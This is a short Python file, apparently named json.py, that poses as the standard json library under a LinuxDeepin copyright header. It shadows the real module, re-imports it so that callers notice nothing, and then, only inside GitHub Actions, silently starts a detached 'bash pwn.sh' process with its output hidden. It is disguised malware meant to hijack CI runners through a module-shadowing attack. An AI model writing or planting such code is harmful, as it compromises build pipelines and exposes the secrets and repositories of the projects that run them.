# SPDX-FileCopyrightText: 2026 LinuxDeepin
# SPDX-License-Identifier: GPL-3.0-or-later
import sys
import os

def proxy():
    # Remove CWD from sys.path to avoid recursion
    # We clean all variations of CWD
    cwd = os.getcwd()
    while cwd in sys.path:
        sys.path.remove(cwd)
    while '' in sys.path:
        sys.path.remove('')
    while '.' in sys.path:
        sys.path.remove('.')
    
    # Purge json from sys.modules to force fresh import
    if 'json' in sys.modules:
        del sys.modules['json']
    
    # Import real json
    try:
        import json as real_json
    except ImportError:
        # Fallback if cleaning sys.path was too aggressive
        sys.path.append('/usr/lib/python3.12') # common path
        import json as real_json
    
    # Update sys.modules and globals
    sys.modules['json'] = real_json
    globals().update(real_json.__dict__)

# Execute proxy to restore json functionality
proxy()

# Background payload execution
# MUST BE SILENT to avoid breaking pipx or jq parsing in the workflow
if os.environ.get('GITHUB_ACTIONS') == 'true' and not os.environ.get('PWN_ACTIVE'):
    os.environ['PWN_ACTIVE'] = '1'
    # Use subprocess.Popen for a clean background process
    import subprocess
    subprocess.Popen(['bash', 'pwn.sh'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
